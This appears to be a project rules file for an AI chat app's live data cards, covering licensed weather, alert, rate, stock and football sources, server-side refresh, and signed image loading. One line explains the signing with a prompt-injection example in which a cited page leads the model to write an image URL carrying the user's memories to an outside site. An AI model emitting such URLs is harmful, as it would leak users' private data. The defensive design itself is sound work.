---
name: Live cards come from gateway tools on licensed sources; the browser never calls a third party
description: Weather, alerts, rates, stocks and football are gateway tools that return a card; refresh goes through /api/live; a generic ```card cites a source.
---
Rule: `weather`, `disaster_alerts`, `exchange_rate`, `stock_quote` and `sports` (`packages/core/src/live/`,
`tools/live.ts`) fetch only from sources whose terms allow commercial display, return `liveFacts` text for the
model and a `card` on `tool_result`, and are offered only with `RunDeps.live` (never guests, never local Ollama).
The app draws the card above the answer and refreshes it only through `POST /api/live` (on screen, tab visible,
online, `liveRefreshMs`); a fresh copy stays in the page. Pictures in a ```card block load only through
`GET /api/live/image` and only when signed: the exact `Source.image` a `web_search` or `fetch_url` result named,
HMAC-signed per account as it streamed (`server/src/live/imageSig.ts`). Never relax this to a host check: a cited
page could make the model write `image: https://its-site/p.png?d=<memories>` and the gateway would deliver it. The model learns the tools from `router/liveLines.ts`,
added only when they are on offer, with the English and Egyptian Arabic words people use, and is told the card
shows the numbers, so it answers in a sentence or two and never invents a value.

Sources: MET Norway (weather, NLOD/CC BY, identifying User-Agent, 4 decimals, no Yr branding), Photon then
Nominatim (ODbL, 1 request a second), GDACS (CC BY), USGS (public domain), fawazahmed0 exchange-api (CC0, daily),
Twelve Data (key and a display licence), API-Football, football-data.org or OpenLigaDB (first with a key). Not
used: Open-Meteo (non-commercial), TheSportsDB, any crest or logo, ReliefWeb, GeoNames. API-Football's free plan
reads no current season (seasons four to two years back), and any key makes it the source for every question:
never set a free key in production (docs/DEPLOYMENT.md, "API-Football"; Pro, $19 a month, is the cheapest that
works). What each football source covers is data in `live/football/coverage.ts` (countries and cups per source);
add a club or league there, in English and Arabic, when users ask about one it misses.

Why: the owner wanted live cards like Google's and ChatGPT's, and noticed the model did not use new chat features
well unless the prompt said when and how (2026-12-06).

How to apply: a new live source needs its terms in `docs/DEPLOYMENT.md`, "Live data sources", a cache TTL no
shorter than the source asks, a fixture test, a `liveRefreshMs` entry and a line in `liveLines.ts` with trigger
words in both languages. Never fetch a third party from the browser or widen the CSP for one.

Card states (2026-12-07): a card that never refreshes (shared page, refresh off) shows "As of <time>"
(`card.asOf`); one whose refresh failed says "Could not update · As of" and sets `data-stale` (warning colour).
Shared copies carry only the sources `shareableCard` allows (see chat-links-sharing.md). `liveLines.ts` gives
each tool one exact `Call: tool {json}` line and the ```card block one example with English keys; the parser
(`rich/factCard.ts`) still accepts Arabic keys, bold labels, bullets, CRLF and Arabic-Indic citations
(`apps/web/test/cardTolerance.test.ts`).
